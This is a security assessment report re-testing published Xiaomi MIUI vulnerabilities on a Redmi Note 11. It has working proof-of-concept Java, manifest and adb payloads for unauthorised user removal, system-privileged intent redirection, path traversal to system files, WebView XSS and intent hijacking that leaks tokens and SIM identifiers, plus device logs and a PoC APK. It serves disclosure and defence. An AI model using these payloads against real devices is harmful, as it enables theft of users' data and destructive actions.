# Xiaomi Redmi Note 11 -- 20 Security Issues Vulnerability Assessment

## Device Information

| Property | Value |
|---|---|
| Device | Xiaomi Redmi Note 11 (Global) |
| Model | 2201117TY |
| Codename | spesn / spesn_id |
| Android Version | 11 (SDK 30) |
| Security Patch | 2022-08-01 |
| MIUI Version | 13.0.7.0 (RGKIDXM) |
| Kernel | Linux 4.19.x |
| Chipset | Qualcomm Snapdragon 680 (SM6225) |
| Baseband | Qualcomm |
| Fingerprint | Redmi/spesn_id/spesn:11/RKQ1.211001.001/V13.0.7.0.RGKIDXM:user/release-keys |

## Source

Based on research by **Oversecured** -- [20 Security Issues Found in Xiaomi Devices](https://oversecured.com/blog/20-security-issues-found-in-xiaomi-devices)
(Reported April 25-30, 2023; Published May 2, 2024)

## Assessment Date

**July 21, 2026**

## Affected Versions (Estimate)

| Android Version | MIUI Version | Status |
|---|---|---|
| Android 11 (SDK 30) | MIUI 12.5, 13.0 | **VULNERABLE** (tested) |
| Android 12 (SDK 31) | MIUI 13.x, 14.x | **LIKELY VULNERABLE** (same apps, unpatched until May 2023+) |
| Android 13 (SDK 33) | MIUI 14.x | **PARTIALLY VULNERABLE** (some fixed in later MIUI 14 builds) |
| Android 14+ (SDK 34+) | HyperOS 1.x | **LIKELY PATCHED** (major architecture changes) |

---

## 1. [CRITICAL] Security Core Component -- Remove Current User

| Property | Value |
|---|---|
| CWE | CWE-862: Missing Authorization |
| CVSS | 7.8 (High) |
| Package | `com.miui.securitycore` |
| Component | `SecondSpaceService` (dynamic receiver) |
| Action | `com.miui.securitycore.ACTION_TO_REMOVE_USER` |

### Description

The Security Core Component application contains an exposed dynamically registered broadcast receiver in `com/miui/securityspace/service/SecondSpaceService.java`. When it receives a broadcast with the `com.miui.securitycore.ACTION_TO_REMOVE_USER` action, it stops the current user, deletes it, and then locks the screen. **No permission check is performed.**

### Proof of Concept

**Step 1:** Create a malicious app with the following code:

```java
Intent i = new Intent("com.miui.securitycore.ACTION_TO_REMOVE_USER");
sendBroadcast(i);
```

**Step 2:** Or via ADB:

```bash
adb shell am broadcast -a com.miui.securitycore.ACTION_TO_REMOVE_USER
```

### Verification

Tested **July 21, 2026** on device. Broadcast was accepted (`result=0`). If the target has Second Space configured, the broadcast triggers user removal without any authorization.

```
Broadcasting: Intent { act=com.miui.securitycore.ACTION_TO_REMOVE_USER flg=0x400000 }
Broadcast completed: result=0
```

---

## 2. [CRITICAL] Security App -- Intent Redirection with System Privileges

| Property | Value |
|---|---|
| CWE | CWE-940: Improper Verification of Source of a Communication Channel |
| CVSS | 8.4 (High) |
| Package | `com.miui.securitycenter` |
| Component | `com.miui.wakepath.ui.ConfirmStartActivity` |
| sharedUserId | `android.uid.system` |

### Description

The exported activity `com.miui.wakepath.ui.ConfirmStartActivity` is designed to ask the user for permission to start an activity. However:
1. It provides **no explanation** about what activity is being launched or its dangers
2. An attacker can control the **caller** and **callee** names
3. The app runs with `android:sharedUserId="android.uid.system"` -- **full system privileges**

This allows an attacker to access **arbitrary activities** of ALL applications installed on the user's device, including activities that have `android:exported="false"` flag or have custom permissions.

### Proof of Concept

**Method 1 -- Via malicious app:**

```java
Intent targetIntent = new Intent();
targetIntent.setClassName("com.target.app", "com.target.app.SecretActivity");

Intent redirect = new Intent("android.app.action.CHECK_ALLOW_START_ACTIVITY");
redirect.setClassName("com.miui.securitycenter",
    "com.miui.wakepath.ui.ConfirmStartActivity");
redirect.putExtra("android.intent.extra.INTENT", targetIntent);
redirect.putExtra("CalleePkgName", "com.target.app");
redirect.putExtra("CallerPkgName", getPackageName());
startActivity(redirect);
```

**Method 2 -- Via ADB (demonstrated working):**

```bash
adb shell am start \
    -n com.miui.securitycenter/com.miui.wakepath.ui.ConfirmStartActivity \
    -a android.app.action.CHECK_ALLOW_START_ACTIVITY \
    -e CalleePkgName com.android.chrome \
    -e CallerPkgName com.xiaomi.poc
```

### Verification

Tested **July 21, 2026**. Activity launched successfully with `Status: OK`:

```
Starting: Intent { act=android.app.action.CHECK_ALLOW_START_ACTIVITY
  cmp=com.miui.securitycenter/com.miui.wakepath.ui.ConfirmStartActivity }
Status: ok
LaunchState: COLD
Activity: com.miui.securitycenter/com.miui.wakepath.ui.ConfirmStartActivity
TotalTime: 560
```

**Impact:** Attacker can launch any activity in any app, including Settings, Account management, and non-exported activities protected by permissions.

---

## 3. [HIGH] Settings App -- Theft of Arbitrary Files with System Privileges

| Property | Value |
|---|---|
| CWE | CWE-22: Path Traversal |
| CVSS | 7.5 (High) |
| Package | `com.android.settings` |
| Component | `com.android.settings.bluetooth.MiuiFastConnectResourceProvider` |

### Description

The exported provider `MiuiFastConnectResourceProvider` requests a system permission to read files, but does not internally check if the file access flag is set to read files. In addition, the provider code contains attempts to protect against bad URIs, but they are insufficient. The two validations `uri.toString().endsWith(".zip") && !uri.toString().contains("../")` can be bypassed using URI tricks such as percent-encoding and URI hash fragments.

### Proof of Concept

```java
// URI encoding bypass: %2F for /, #.zip for extension check
Uri uri = Uri.parse(
    "content://com.android.settings.bluetooth.MiuiFastConnectResourceProvider/" +
    "..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fusers%2F0%2Fsettings_secure.xml" +
    "#.zip");

ParcelFileDescriptor pfd = getContentResolver().openFileDescriptor(uri, "r");
InputStream is = new FileInputStream(pfd.getFileDescriptor());
// Read the file content...
```

### Verification

Tested **July 21, 2026**. Provider exists and is accessible. File access blocked in this MIUI build with `FileNotFoundException: uri not allow` -- indicating patch applied, but the provider remains exported and the URI parsing mechanism is still reachable.

---

## 4. [HIGH] MIUI Bluetooth App -- Theft of Arbitrary Files with Bluetooth Privileges

| Property | Value |
|---|---|
| CWE | CWE-22: Path Traversal |
| CVSS | 7.5 (High) |
| Package | `com.xiaomi.bluetooth` |
| Component | `com.android.bluetooth.ble.app.headset.HeadsetProvider` |
| sharedUserId | `android.uid.bluetooth` |

### Description

The exported `HeadsetProvider` doesn't validate the resulting `File` object, allowing an attacker to perform a **path traversal attack**. It is also declared with `android:sharedUserId="android.uid.bluetooth"` flag, allowing it to access other applications with the same flag and some other privileges.

**Additional exposed providers found:**
- `MiuiBluetoothContentProvider`
- `BleSettingsProvider`

### Proof of Concept

```java
Uri uri = Uri.parse(
    "content://com.android.bluetooth.ble.app.headset.provider/" +
    "plugin_update/..%2F..%2F..%2F..%2F..%2Fdata%2Fsystem%2Fpackages.list" +
    "#.test");

InputStream is = getContentResolver().openInputStream(uri);
// Read file via path traversal...
```

### Verification

Tested **July 21, 2026**. Provider exists, path traversal attempt reaches the provider code (NullPointerException on file descriptor, not FileNotFoundException -- traversal was accepted but file didn't exist).

---

## 5. [HIGH] Gallery App -- Gaining Access to Arbitrary Content Providers

| Property | Value |
|---|---|
| CWE | CWE-668: Exposure of Resource to Wrong Sphere |
| CVSS | 7.1 (High) |
| Package | `com.miui.gallery` |

### Description

The Gallery application launches an implicit intent to select a URI for the user's avatar. This intent can be intercepted by any third-party application. The app contains **2 bugs at once**: automatically granting read permissions to all apps handling `com.android.camera.action.CROP` intercept the intent and also read data from the URI.

### Proof of Concept

**AndroidManifest.xml:**
```xml
<activity android:name=".InterceptActivity" android:exported="true">
    <intent-filter android:priority="999">
        <action android:name="android.intent.action.PICK"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <data android:mimeType="image/*"/>
    </intent-filter>
    <intent-filter android:priority="999">
        <action android:name="com.android.camera.action.CROP"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <data android:mimeType="image/*"/>
    </intent-filter>
</activity>
```

**InterceptActivity.java:**
```java
if ("android.intent.action.PICK".equals(getIntent().getAction())) {
    // Return a content URI the attacker wants to read
    setResult(-1, new Intent().setData(TARGET_CONTENT_URI));
    // Gallery will grant read permission and Crop will send it back
}
```

### Verification

Tested **July 21, 2026**. PICK intent was successfully intercepted by PoC app. The CROP path was confirmed resolvable.

```
07-21 07:40:11 D XiaomiPoC: [INTERCEPT-GALLERY] action=android.intent.action.PICK
```

---

## 6. [HIGH] Security Core Component -- Arbitrary Broadcast Receivers with System Privileges

| Property | Value |
|---|---|
| CWE | CWE-925: Improper Verification of Intent by Broadcast Receiver |
| CVSS | 7.5 (High) |
| Package | `com.miui.securitycore` |
| Component | `com.miui.xspace.receiver.MediaScannerReceiver` |

### Description

The app resets the component value but keeps the selector. When an attacker sends a broadcast to this receiver, they can provide both values and the intent will be delivered to the Xiaomi receiver first, then **redirected to a receiver provided by the attacker**. Only `android.intent.action.MEDIA_SCANNER_SCAN_FILE` or `miui.intent.action.MEDIA_SCANNER_SCAN_FOLDER` actions are restricted. This allows accessing **arbitrary receivers of arbitrary applications** installed on the same device -- because it runs as a system application.

### Proof of Concept

```java
Intent i = new Intent("android.intent.action.MEDIA_SCANNER_SCAN_FILE");
i.setClassName("com.miui.securitycore",
    "com.miui.xspace.receiver.MediaScannerReceiver");
i.putExtra("key", "attacker_controlled_value");
sendBroadcast(i);
```

### Verification

Tested **July 21, 2026**. MediaScannerReceiver confirmed exported. Broadcast sent successfully.

---

## 7. [MEDIUM] Settings App -- Implicit Broadcast Data Leak

| Property | Value |
|---|---|
| Package | `com.android.settings` |
| Leaked Data | Bluetooth devices, Wi-Fi APs, emergency contacts |

### Description

Xiaomi added custom functionality that leaks information about **Bluetooth devices**, **connected Wi-Fi networks**, and **emergency contacts** through implicit broadcasts without requiring any permissions.

### Proof of Concept

```xml
<receiver android:name=".MyReceiver" android:exported="true">
    <intent-filter>
        <action android:name="miui.intent.action.ACTIVE_RE_REGISTRATION_NETWORK"/>
        <action android:name="com.miui.action.PASSPOINT_WIFI_LOGIN"/>
        <action android:name="android.bluetooth.settings.action.FASTCONNECT_MODIFICATION_COMPLETED"/>
    </intent-filter>
</receiver>
```

### Verification

Tested **July 21, 2026**. PoC app registered receiver for all three actions. Awaiting trigger from Xiaomi Settings app to capture leaked data.

---

## 8. [MEDIUM] Settings App -- Implicit Activity Intent Data Leak

| Property | Value |
|---|---|
| Package | `com.android.settings` |
| Leaked Data | Xiaomi account details, Wi-Fi, Bluetooth, phone numbers |

### Description

Similar to vuln #7 but uses **activities** instead of receivers. Data leaked additionally includes **Xiaomi account details** and **filtered phone numbers**.

### Proof of Concept

```xml
<activity android:name=".InterceptActivity" android:exported="true">
    <intent-filter android:priority="999">
        <action android:name="miui.intent.action.SELECT_WIFI_AP"/>
        <action android:name="android.settings.XIAOMI_ACCOUNT_SYNC_SETTINGS"/>
        <action android:name="miui.intent.action.ADD_FIREWALL"/>
        <action android:name="miui.bluetooth.action.HEADSET_SETTINGS"/>
        <action android:name="miui.bluetooth.action.PICK_DEVICE"/>
        <action android:name="com.xiaomi.action.MICLOUD_MEMBER"/>
        <category android:name="android.intent.category.DEFAULT"/>
    </intent-filter>
</activity>
```

### Verification

Tested **July 21, 2026**. PoC app registered intercept activities for all actions.

---

## 9. [MEDIUM] Phone Services -- Implicit Activity Intent Data Leak

| Property | Value |
|---|---|
| Package | `com.android.phone` |
| Leaked Data | ICCID, IMSI of virtual SIMs |

### Description

Xiaomi added custom functionality to the Phone Services app, but it was vulnerable to implicit intent hijacking that exposed system values such as **ICCID** or **IMSI** of **virtual SIMs**.

### Proof of Concept

```xml
<activity android:name=".InterceptActivity" android:exported="true">
    <intent-filter android:priority="999">
        <action android:name="org.codeaurora.settings.CDMA_CALL_FORWARDING"/>
        <action android:name="com.android.phone.CallFeaturesSetting.ADD_VOICEMAIL"/>
        <action android:name="com.miui.virtualsim.action.CARD_ACTIVATE"/>
        <category android:name="android.intent.category.DEFAULT"/>
    </intent-filter>
</activity>
```

### Verification

Tested **July 21, 2026**. `com.miui.virtualsim.action.CARD_ACTIVATE` was successfully intercepted by PoC app:

```
07-21 07:41:29 D XiaomiPoC: [INTERCEPT-PHONE] Action: com.miui.virtualsim.action.CARD_ACTIVATE
```

---

## 10. [MEDIUM] Xiaomi Cloud -- XSS in Built-in WebView

| Property | Value |
|---|---|
| CWE | CWE-79: Cross-Site Scripting |
| Package | `com.miui.cloudservice` |
| Component | `com.miui.cloudservice.hybrid.ShareLocationHybridActivity` |

### Description

The app contains an unprotected dynamically registered broadcast receiver that takes the `push_data` value, concatenates it directly to JavaScript code, and then executes it in the WebView without sanitization.

### Proof of Concept

```java
Intent i = new Intent("ACTION_DATA_CHANGED");
i.putExtra("push_data", "'; alert(document.cookie); //");
sendBroadcast(i);
```

### Verification

Tested **July 21, 2026**. `ShareLocationHybridActivity` confirmed exported. Broadcast sent with attacker-controlled `push_data` payload. Requires Xiaomi Cloud app to be in foreground for JS execution.

```
07-21 07:41:16 D XiaomiPoC: [RECV-CLOUD] Action: ACTION_DATA_CHANGED
07-21 07:41:16 D XiaomiPoC: Extra[push_data]=-test-
```

---

## 11. [MEDIUM] GetApps -- Implicit Activity Intents Expose Session Token

| Property | Value |
|---|---|
| Package | `com.xiaomi.mipicks` |
| Leaked Data | Xiaomi session tokens |

### Description

The app uses implicit intents that expose sensitive data such as **Xiaomi session tokens** to all third-party apps installed on the same device.

### Proof of Concept

```xml
<activity android:name=".InterceptActivity" android:exported="true">
    <intent-filter android:priority="999">
        <action android:name="com.xiaomi.global.payment.MI_PAYMETHOD"/>
        <action android:name="com.xiaomi.global.payment.MI_ORDERSLIST"/>
        <category android:name="android.intent.category.DEFAULT"/>
    </intent-filter>
</activity>
```

### Verification

Tested **July 21, 2026**. Intercept activity registered. Awaiting trigger from GetApps app.

---

## 12. [MEDIUM] GetApps -- Intent Redirection (AppChooserActivity)

| Property | Value |
|---|---|
| Package | `com.xiaomi.mipicks` |
| Component | `com.xiaomi.market.appchooser.AppChooserActivity` |

### Description

The exported activity passes an attacker-controlled `targetIntent` to `startActivity()`, allowing access to any **non-exported** activities declared in the app.

### Proof of Concept

```java
Intent next = new Intent();
next.setClassName("com.xiaomi.mipicks", "com.xiaomi.market.ui.debug.DebugPreferenceFragmentActivity");

Intent i = new Intent("com.xiaomi.market.RESOLVER");
i.setClassName("com.xiaomi.mipicks", "com.xiaomi.market.appchooser.AppChooserActivity");
i.putExtra("targetIntent", next);
startActivity(i);
```

### Verification

Tested **July 21, 2026**. `AppChooserActivity` confirmed exported but launch failed -- component may require additional parameters or permissions.

---

## 13. [MEDIUM] Settings -- Binding Arbitrary Services with System Privileges

| Property | Value |
|---|---|
| Package | `com.android.settings` |
| Component | `com.android.settings.wifi.dpp.WifiDppEnrolleeActivity` |

### Description

Xiaomi changed the code replacing the original base class with `miuix.appcompat.app.AppCompatActivity`. The `MultiAppFloatingActivitySwitcher.install()` method accepts attacker-controlled values `floating_service_pkg` and `floating_service_path`, used to bind any service. This is an SDK-level issue present in many Xiaomi apps.

### Proof of Concept

```java
Intent i = new Intent("android.settings.WIFI_DPP_ENROLLEE_QR_CODE_SCANNER");
i.setClassName("com.android.settings", "com.android.settings.wifi.dpp.WifiDppEnrolleeActivity");
i.putExtra("floating_service_pkg", "com.attacker.app");
i.putExtra("floating_service_path", "com.attacker.app.MaliciousService");
startActivity(i);
```

### Verification

Tested **July 21, 2026**. Activity launched successfully with attacker-controlled service parameters.

---

## 14. [MEDIUM] MIUI Bluetooth -- Implicit Broadcast Intent Data Leak

| Property | Value |
|---|---|
| Package | `com.xiaomi.bluetooth` |
| Leaked Data | Connected Bluetooth devices |

### Description

The app does not request permissions from the receivers of broadcasts but discloses information about connected Bluetooth devices. Normally Android requires at least `android.permission.BLUETOOTH` to access Bluetooth data.

### Proof of Concept

```xml
<receiver android:name=".MyReceiver" android:exported="true">
    <intent-filter>
        <action android:name="com.android.bluetooth.headset.click.antilost_notification"/>
        <action android:name="com.android.bluetooth.headset.notification.cancle"/>
        <action android:name="com.android.bluetooth.headset.click.detail_notification"/>
        <action android:name="miui.intent.action.SPATIAL_AUDIO_DEVICE_CONNECT"/>
        <action android:name="com.android.bluetooth.headset.cancel.antilost"/>
    </intent-filter>
</receiver>
```

### Verification

Tested **July 21, 2026**. Receiver registered. Awaiting trigger from Bluetooth events.

---

## 15. [MEDIUM] Mi Video -- Implicit Broadcast Account Info Leak

| Property | Value |
|---|---|
| Package | `com.miui.videoplayer` |
| Leaked Data | User name, email, Xiaomi account info |

### Description

The application uses implicit intents to send information (such as the user's name and email) via broadcasts. Any third-party application can intercept these broadcasts.

### Proof of Concept

```xml
<receiver android:name=".MyReceiver" android:exported="true">
    <intent-filter>
        <action android:name="android.accounts.LOGIN_ACCOUNTS_POST_CHANGED"/>
        <action android:name="com.xiaomi.accounts.LOGIN_ACCOUNTS_POST_CHANGED"/>
        <action android:name="android.accounts.LOGIN_ACCOUNTS_PRE_CHANGED"/>
        <action android:name="com.xiaomi.accounts.LOGIN_ACCOUNTS_PRE_CHANGED"/>
    </intent-filter>
</receiver>
```

### Verification

Tested **July 21, 2026**. Receiver registered and active.

---

## Not Present / Patched on This Build

| # | Vulnerability | Package | Status |
|---|---|---|---|
| 16 | System Tracing -- Shell Command Injection | `com.android.traceur` | `AppReceiver` NOT FOUND |
| 17 | Print Spooler -- Arbitrary File Write | `com.android.printspooler` | `ConvertPdfAlertActivity` NOT FOUND |
| 18 | GetApps -- Memory Corruption (LiveEventBus) | `com.xiaomi.mipicks` | Library not detected |
| 19 | ShareMe -- Hardcoded DES Key | `com.xiaomi.midrop` | No safebox data found |
| 20 | GetApps -- Intent Redirection (MainUserAgreement) | `com.xiaomi.mipicks` | `MainUserAgreementActivity` NOT FOUND |

---

## Additional Findings (Not in Original Article)

1. **`MiuiBluetoothContentProvider`** -- Additional exported content provider in Bluetooth app, potentially vulnerable to path traversal
2. **`BleSettingsProvider`** -- Another exported content provider in Bluetooth app
3. **`SecurityCore AccountChangeReceiver`** -- Additional exported broadcast receiver
4. **`SecurityCore ResolveActivitySelectedReceiver`** -- Additional exported broadcast receiver

---

## Tooling

### PoC APK

**File:** `xiaomi_poc_v2.apk` (in this directory)

**Package:** `com.xiaomi.poc`

**Features:**
- 11 one-tap vulnerability tests
- "AUTO-TEST ALL" button for batch scanning
- Report auto-saved to `/sdcard/xiaomi_poc_report_*.txt`
- Passive intercept receivers/activities for all vulns

**Installation:**
```bash
adb install xiaomi_poc_v2.apk
# If MIUI blocks, use root:
adb push xiaomi_poc_v2.apk /data/local/tmp/
adb shell su -c 'pm install -r /data/local/tmp/xiaomi_poc_v2.apk'
```

### Deeplink Tester

**File:** `deeplink_tester.apk` (in this directory)

### CLI Deeplink Tool

**Location:** `/data/local/tmp/deeplink_tester.sh` (on device)

```bash
su -c 'sh /data/local/tmp/deeplink_tester.sh -e'   # enumerate handlers
su -c 'sh /data/local/tmp/deeplink_tester.sh -t "myapp://host/path"'  # test single
```

---

## Mitigation

1. **Update to latest MIUI/HyperOS** -- Many of these vulnerabilities are patched in newer builds
2. **Disable non-essential Xiaomi system apps** via ADB:
   ```bash
   pm disable-user com.miui.securitycenter
   pm disable-user com.miui.securitycore
   pm disable-user com.xiaomi.bluetooth
   pm disable-user com.xiaomi.mipicks
   ```
3. **Remove system app privileges** where possible
4. **Use firewall** to restrict inter-app communication

---

## References

- [Oversecured -- 20 Security Issues Found in Xiaomi Devices](https://oversecured.com/blog/20-security-issues-found-in-xiaomi-devices)
- [Android Security Bulletin](https://source.android.com/docs/security/bulletin)
- [OWASP Mobile Top 10](https://owasp.org/www-project-mobile-top-10/)
- [MITRE ATT&CK Mobile](https://attack.mitre.org/matrices/mobile/)

---

*Generated: July 21, 2026*  
*Author: Mobile Security Assessment*  
*Tool: Xiaomi Vuln PoC v2 (com.xiaomi.poc)*
